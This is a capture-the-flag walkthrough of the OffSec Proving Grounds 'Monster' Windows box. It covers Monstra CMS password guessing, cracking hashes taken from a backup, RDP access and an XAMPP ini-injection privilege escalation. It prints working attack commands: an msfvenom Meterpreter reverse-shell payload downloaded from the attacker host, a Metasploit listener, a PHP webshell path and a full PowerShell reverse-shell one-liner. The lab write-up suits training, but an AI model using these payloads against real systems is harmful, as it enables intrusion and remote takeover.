---
layout: post
title: "Offsec Proving Grounds - Monster Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-01-23
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows, monstra-cms, weak-password, backup-exfil, md5-crack]
img: ":2026-01-23-monster/Pasted-image-20260123160533.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**monster** — Windows · Intermediate Difficulty

Attack surface: monstra-cms, weak-password, backup-exfil, md5-crack, rdp, xampp.

**local.txt:** `proof.txt flag:`
**proof.txt:** ````powershell`

# Monster

IP: 192.168.120.156
Kali: 192.168.45.163

Add to /etc/hosts: `192.168.120.156 monster.pg`

local.txt flag:
proof.txt flag:

```powershell
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt; Get-FileHash C:\Users\Administrator\Desktop\proof.txt -Algorithm MD5; ipconfig
```

## Credentials

| User | Password | Source |
|---|---|---|
| admin | wazowski | Monstra CMS (from static page name) |
| mike | Mike14 | MD5PASSSALTx02 hash crack (users.table.xml in CMS backup) |

## Vulnerabilities

| Vulnerability | Service | Impact |
|---|---|---|
| Weak/guessable admin password | Monstra CMS 3.0.4 | Authenticated admin access |
| Backup download exposes user hash DB | Monstra backup system | Hash recovery → mike creds |
| MD5PASSSALTx02 hash (default salt) | Monstra user DB | Crackable with mdxfind + rockyou |
| mike has RDP access | RDP port 3389 | Desktop session |
| Writable XAMPP xampp-control.ini | XAMPP 7.3.10-1 | Payload path injection → Administrator shell |

## Attack Chain

1. Nmap → ports 80, 443 (Apache/Monstra CMS), 3389 (RDP)
2. ffuf → `/blog` endpoint; add `monster.pg` to `/etc/hosts`
3. Monstra CMS 3.0.4 — login `admin:wazowski` (guessed from static page)
4. Admin panel → Create Backup → download zip → extract
5. `grep -Rl password C:/` → `users.table.xml` → mike's MD5PASSSALTx02 hash
6. mdxfind with default salt `YOUR_SALT_HERE` + rockyou → `mike:Mike14`
7. xfreerdp as `mike:Mike14` → RDP desktop
8. `C:\xampp\xampp-control.ini` writable → replace editor path with msfvenom payload
9. Admin opens XAMPP Control Panel → triggers payload → Meterpreter as Administrator

---

# Recon

## Nmap

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

```
PORT     STATE SERVICE
80/tcp   open  http     Apache 2.4.41 (Win64) PHP/7.3.10 — "Mike Wazowski"
443/tcp  open  ssl/http Apache 2.4.41
3389/tcp open  ms-wbt-server — MIKE-PC (Windows 10.0.19041)
```

## Web Enumeration

```bash
ffuf -c -w /usr/share/wordlists/dirb/common.txt -u http://192.168.120.156/FUZZ -t 500 -fc 403,404
```

Found `/blog` (301). The blog page failed to load correctly until I added `monster.pg` to `/etc/hosts` — JavaScript was referencing that domain. After adding it, the page loaded as **Monstra CMS 3.0.4**.

---

# Exploitation

## Monstra CMS — Weak Admin Password

I navigated to `http://monster.pg/blog/admin` and tried the name from the static page as the password:

```
admin:wazowski
```

Logged in successfully.

## CMS Backup → Hash Extraction

The admin panel has a Backup page at `/blog/admin/index.php?id=backup`. I created a new backup and downloaded the zip.

```bash
unzip 2022-02-24-03-08-59.zip
grep -Rl password C:/
# C:/xampp/htdocs/blog/storage/database/users.table.xml
```

```bash
xmllint --format C:/xampp/htdocs/blog/storage/database/users.table.xml
```

```xml
<login>admin</login>
<password>a2b4e80cd640aaa6e417febe095dcbfc</password>

<login>mike</login>
<password>844ffc2c7150b93c4133a6ff2e1a2dba</password>
```

## Hash Cracking — mdxfind

Monstra uses MD5 with salt `YOUR_SALT_HERE` by default. I confirmed the hash format using the known admin hash:

```bash
echo "YOUR_SALT_HERE" > salt.txt
echo "wazowski" > pass.txt
echo "a2b4e80cd640aaa6e417febe095dcbfc" | ./mdxfind -h 'MD5' -s salt.txt pass.txt -i 5
# MD5PASSSALTx02 a2b4e80cd640aaa6e417febe095dcbfc:YOUR_SALT_HERE:wazowski ✓
```

Then cracked mike's hash:

```bash
echo "844ffc2c7150b93c4133a6ff2e1a2dba" | ./mdxfind -h 'MD5PASSSALT' -s salt.txt /usr/share/wordlists/rockyou.txt -i 2
# MD5PASSSALTx02 844ffc2c7150b93c4133a6ff2e1a2dba:YOUR_SALT_HERE:Mike14
```

Credentials: `mike:Mike14`

## RDP as mike

```bash
xfreerdp /cert:ignore /u:mike /p:Mike14 /v:192.168.120.156 /clipboard /dynamic-resolution
```

Desktop session as mike on MIKE-PC.

---

# Privilege Escalation

## XAMPP xampp-control.ini Injection (CVE-2020-11107)

XAMPP 7.3.10-1 is vulnerable — the `xampp-control.ini` file is world-writable and stores the path to the editor binary opened by the XAMPP Control Panel when Administrator uses it.

Generated msfvenom payload on Kali:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.45.163 LPORT=1411 -f exe -o msf.exe
python3 -m http.server 80
```

Downloaded to target from RDP session:

```powershell
iwr http://192.168.45.163/msf.exe -OutFile C:\Users\Mike\Downloads\msf.exe
```

Injected payload path into `xampp-control.ini`:

```powershell
$file = "C:\xampp\xampp-control.ini"
$find = ((Get-Content $file)[2] -Split "=")[1]
$replace = "C:\Users\Mike\Downloads\msf.exe"
(Get-Content $file) -replace $find, $replace | Set-Content $file
```

Started Metasploit listener:

```bash
msfconsole -q
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set lhost 192.168.45.163
set lport 1411
run
```

Waited for the Administrator to open XAMPP Control Panel. Within minutes:

```
[*] Meterpreter session 1 opened
meterpreter > getuid
Server username: MIKE-PC\Administrator
```

```powershell
# From meterpreter shell:
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt
```

---

## Notes / Alternate Path

My session used a **theme editor PHP webshell** upload (`/blog/public/themes/default/2gerz.chunk.php`) with a PowerShell reverse shell, bypassing the failed file manager upload entirely. The theme editor in Monstra allows editing PHP files directly — injecting a webshell there avoids the upload filter entirely.

```powershell
# PS reverse shell used in alternate path:
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('192.168.45.163',1337);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

- mdxfind binary: <https://www.techsolvency.com/pub/bin/mdxfind/mdxfind.static>
- CVE-2020-11107 reference: <https://github.com/S1lkys/CVE-2020-11107>
- The ini injection requires waiting for Administrator to interact with XAMPP Control Panel — may take several minutes on PG.
